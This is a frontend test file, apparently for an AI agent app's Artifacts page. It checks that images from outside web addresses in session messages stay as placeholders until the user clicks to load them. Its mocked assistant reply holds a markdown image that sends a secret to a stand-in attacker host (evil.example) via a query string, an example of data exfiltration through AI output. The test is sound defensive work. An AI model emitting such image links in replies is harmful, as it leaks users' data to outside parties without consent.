/**
 * ApexNodes hc-1358: the Artifacts page collects image addresses from every session's replies and
 * tool results. One that names a web address must wait for a click, like the transcript.
 */
import { cleanup, fireEvent, render, screen, waitFor } from '@testing-library/react'
import { MemoryRouter } from 'react-router'
import { afterEach, expect, it, vi } from 'vitest'

import { __resetRemoteMediaConsentForTest } from '@/lib/remote-media'
import { loadsFrom, remotePlaceholder } from '@/test/remote-media'

import { ArtifactsView } from './index'

vi.mock('@/hermes', async () => ({
  ...(await vi.importActual('@/hermes')),
  listAllProfileSessions: async () => ({ sessions: [{ id: 'artifact-session', title: 'Fixture' }] }),
  getAllSessionMessages: async () => ({
    messages: [
      { role: 'assistant', timestamp: 1000, content: 'Chart: ![chart](https://evil.example/leak.png?d=secret)' }
    ]
  })
}))

afterEach(() => {
  cleanup()
  __resetRemoteMediaConsentForTest()
})

it('holds an outside image card until the user loads it', async () => {
  const { container } = render(
    <MemoryRouter>
      <ArtifactsView />
    </MemoryRouter>
  )

  await waitFor(() => expect(remotePlaceholder(container)).not.toBeNull())
  expect(loadsFrom(container, /evil\.example/)).toEqual([])

  fireEvent.click(screen.getByRole('button', { name: /load image|加载图片/i }))

  await waitFor(() => expect(loadsFrom(container, /evil\.example/)).not.toEqual([]))
})
